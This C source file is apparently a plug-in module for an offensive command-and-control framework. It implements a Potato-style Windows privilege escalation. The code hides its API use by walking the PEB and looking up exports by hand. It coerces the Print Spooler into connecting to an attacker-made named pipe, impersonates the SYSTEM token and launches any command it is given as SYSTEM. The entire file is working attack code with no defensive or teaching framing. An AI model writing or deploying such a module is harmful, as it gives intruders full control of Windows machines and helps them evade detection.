#include "../../module_interface.h"
#include <bcrypt.h>
#include <winternl.h>

// PEB-based LdrLoadDll resolution for module context
static HMODULE mod_load_dll(const char* name) {
    typedef NTSTATUS(NTAPI* LdrLoadDll_t)(PWCHAR, PULONG, PUNICODE_STRING, HMODULE*);
    typedef NTSTATUS(NTAPI* LdrGetDllHandle_t)(PWCHAR, PULONG, PUNICODE_STRING, HMODULE*);

    HMODULE hNtdll;
#ifdef _WIN64
    PPEB peb = (PPEB)__readgsqword(0x60);
#else
    PPEB peb = (PPEB)__readfsdword(0x30);
#endif
    PLIST_ENTRY head = &peb->Ldr->InMemoryOrderModuleList;
    PLIST_ENTRY entry = head->Flink;
    hNtdll = NULL;
    while (entry != head) {
        PLDR_DATA_TABLE_ENTRY mod = CONTAINING_RECORD(entry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        if (mod->FullDllName.Buffer) {
            PWCHAR fn = mod->FullDllName.Buffer;
            int len = mod->FullDllName.Length / sizeof(WCHAR);
            PWCHAR f = fn;
            for (int i = 0; i < len; i++) if (fn[i] == L'\\') f = &fn[i+1];
            if ((f[0]|0x20)==L'n' && (f[1]|0x20)==L't' && (f[2]|0x20)==L'd' && (f[3]|0x20)==L'l' && (f[4]|0x20)==L'l') {
                hNtdll = (HMODULE)mod->DllBase;
                break;
            }
        }
        entry = entry->Flink;
    }
    if (!hNtdll) return NULL;

    // Manual export lookup for LdrLoadDll
    PBYTE base = (PBYTE)hNtdll;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(base + dos->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)(base + nt->OptionalHeader.DataDirectory[0].VirtualAddress);
    PDWORD names = (PDWORD)(base + exp->AddressOfNames);
    PWORD ords = (PWORD)(base + exp->AddressOfNameOrdinals);
    PDWORD funcs = (PDWORD)(base + exp->AddressOfFunctions);

    LdrLoadDll_t pLoad = NULL;
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        if (strcmp((char*)(base + names[i]), "LdrLoadDll") == 0) {
            pLoad = (LdrLoadDll_t)(base + funcs[ords[i]]);
            break;
        }
    }
    if (!pLoad) return NULL;

    WCHAR wname[256];
    int j = 0;
    while (name[j] && j < 255) { wname[j] = (WCHAR)name[j]; j++; }
    wname[j] = L'\0';
    UNICODE_STRING uName;
    uName.Length = (USHORT)(j * sizeof(WCHAR));
    uName.MaximumLength = uName.Length + sizeof(WCHAR);
    uName.Buffer = wname;
    HMODULE hOut = NULL;
    pLoad(NULL, NULL, &uName, &hOut);
    return hOut;
}

// Potato-family privilege escalation: impersonates SYSTEM via named pipe
// This implements a simplified variant of the PrintSpoofer/GodPotato technique:
// 1. Create a named pipe server
// 2. Coerce a SYSTEM service to connect (via SpoolSS or other)
// 3. Impersonate the connecting client to get SYSTEM token
// 4. Spawn process with the impersonated token

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "sweet_potato",
    .description = "Named pipe impersonation for SYSTEM (requires SeImpersonatePrivilege)"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

static BOOL has_impersonate_priv(void) {
    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) return FALSE;

    DWORD len = 0;
    GetTokenInformation(hToken, TokenPrivileges, NULL, 0, &len);
    TOKEN_PRIVILEGES* privs = (TOKEN_PRIVILEGES*)HeapAlloc(GetProcessHeap(), 0, len);
    if (!privs) { CloseHandle(hToken); return FALSE; }

    BOOL found = FALSE;
    if (GetTokenInformation(hToken, TokenPrivileges, privs, len, &len)) {
        LUID impersonate_luid;
        LookupPrivilegeValueA(NULL, "SeImpersonatePrivilege", &impersonate_luid);

        for (DWORD i = 0; i < privs->PrivilegeCount; i++) {
            if (privs->Privileges[i].Luid.LowPart == impersonate_luid.LowPart &&
                privs->Privileges[i].Luid.HighPart == impersonate_luid.HighPart) {
                found = TRUE;
                break;
            }
        }
    }

    HeapFree(GetProcessHeap(), 0, privs);
    CloseHandle(hToken);
    return found;
}

// Thread function: trigger the spooler to connect back to our pipe
static DWORD WINAPI trigger_spooler(LPVOID param) {
    char* pipe_name = (char*)param;

    // Use RpcOpenPrinter to coerce spooler connection
    typedef DWORD(WINAPI* RpcOpenPrinter_t)(LPWSTR, HANDLE*, LPWSTR, void*, DWORD);
    HMODULE hWinspool = mod_load_dll("winspool.drv");
    if (!hWinspool) return 1;

    typedef BOOL(WINAPI* OpenPrinter_t)(LPWSTR, HANDLE*, void*);
    OpenPrinter_t pOpenPrinter = (OpenPrinter_t)GetProcAddress(hWinspool, "OpenPrinterW");
    if (!pOpenPrinter) { FreeLibrary(hWinspool); return 1; }

    WCHAR target[256];
    WCHAR hostname[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD hostname_len = MAX_COMPUTERNAME_LENGTH + 1;
    GetComputerNameW(hostname, &hostname_len);

    // Convert pipe name to wide
    WCHAR wpipe[256];
    MultiByteToWideChar(CP_ACP, 0, pipe_name, -1, wpipe, 256);

    wsprintfW(target, L"\\\\%s%s", hostname, wpipe);

    HANDLE hPrinter = NULL;
    pOpenPrinter(target, &hPrinter, NULL);
    if (hPrinter) {
        typedef BOOL(WINAPI* ClosePrinter_t)(HANDLE);
        ClosePrinter_t pClosePrinter = (ClosePrinter_t)GetProcAddress(hWinspool, "ClosePrinter");
        if (pClosePrinter) pClosePrinter(hPrinter);
    }

    FreeLibrary(hWinspool);
    return 0;
}

MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    if (!args || args_len == 0) {
        const char* err = "usage: <command_to_run_as_system>";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    if (!has_impersonate_priv()) {
        const char* err = "SeImpersonatePrivilege not held";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Generate random pipe name
    char pipe_name[128];
    BYTE rand[8];
    BCryptGenRandom(NULL, rand, sizeof(rand), BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    wsprintfA(pipe_name, "\\\\.\\pipe\\prism_%02x%02x%02x%02x",
              rand[0], rand[1], rand[2], rand[3]);

    SECURITY_DESCRIPTOR sd;
    InitializeSecurityDescriptor(&sd, SECURITY_DESCRIPTOR_REVISION);
    SetSecurityDescriptorDacl(&sd, TRUE, NULL, FALSE);
    SECURITY_ATTRIBUTES sa = { sizeof(sa), &sd, FALSE };

    HANDLE hPipe = CreateNamedPipeA(pipe_name,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_BYTE | PIPE_WAIT,
        1, 4096, 4096, 0, &sa);

    if (hPipe == INVALID_HANDLE_VALUE) {
        const char* err = "CreateNamedPipe failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Trigger spooler connection in background thread
    char trigger_pipe[128];
    // Extract relative pipe path for spooler
    wsprintfA(trigger_pipe, "\\pipe\\prism_%02x%02x%02x%02x",
              rand[0], rand[1], rand[2], rand[3]);

    HANDLE hThread = CreateThread(NULL, 0, trigger_spooler, trigger_pipe, 0, NULL);

    // Wait for connection
    if (!ConnectNamedPipe(hPipe, NULL) && GetLastError() != ERROR_PIPE_CONNECTED) {
        CloseHandle(hPipe);
        if (hThread) { WaitForSingleObject(hThread, 1000); CloseHandle(hThread); }
        const char* err = "no client connected";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Impersonate the connecting client (should be SYSTEM)
    if (!ImpersonateNamedPipeClient(hPipe)) {
        DisconnectNamedPipe(hPipe);
        CloseHandle(hPipe);
        if (hThread) { WaitForSingleObject(hThread, 1000); CloseHandle(hThread); }
        const char* err = "ImpersonateNamedPipeClient failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // Get impersonated token and duplicate for process creation
    HANDLE hImpToken, hPrimaryToken;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &hImpToken)) {
        RevertToSelf();
        DisconnectNamedPipe(hPipe);
        CloseHandle(hPipe);
        if (hThread) { WaitForSingleObject(hThread, 1000); CloseHandle(hThread); }
        const char* err = "OpenThreadToken failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    DuplicateTokenEx(hImpToken, TOKEN_ALL_ACCESS, NULL,
                     SecurityImpersonation, TokenPrimary, &hPrimaryToken);
    RevertToSelf();

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    si.lpDesktop = "WinSta0\\Default";

    char cmd[1024];
    DWORD copy_len = min(args_len, sizeof(cmd) - 1);
    memcpy(cmd, args, copy_len);
    cmd[copy_len] = '\0';

    BOOL spawned = CreateProcessAsUserA(hPrimaryToken, NULL, cmd, NULL, NULL,
                                        FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

    CloseHandle(hPrimaryToken);
    CloseHandle(hImpToken);
    DisconnectNamedPipe(hPipe);
    CloseHandle(hPipe);
    if (hThread) { WaitForSingleObject(hThread, 5000); CloseHandle(hThread); }

    if (!spawned) {
        const char* err = "CreateProcessAsUser with SYSTEM token failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    char result[128];
    int len = wsprintfA(result, "SYSTEM shell spawned as PID %lu", pi.dwProcessId);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    *output_len = len;
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, result, *output_len);
    return MOD_SUCCESS;
}
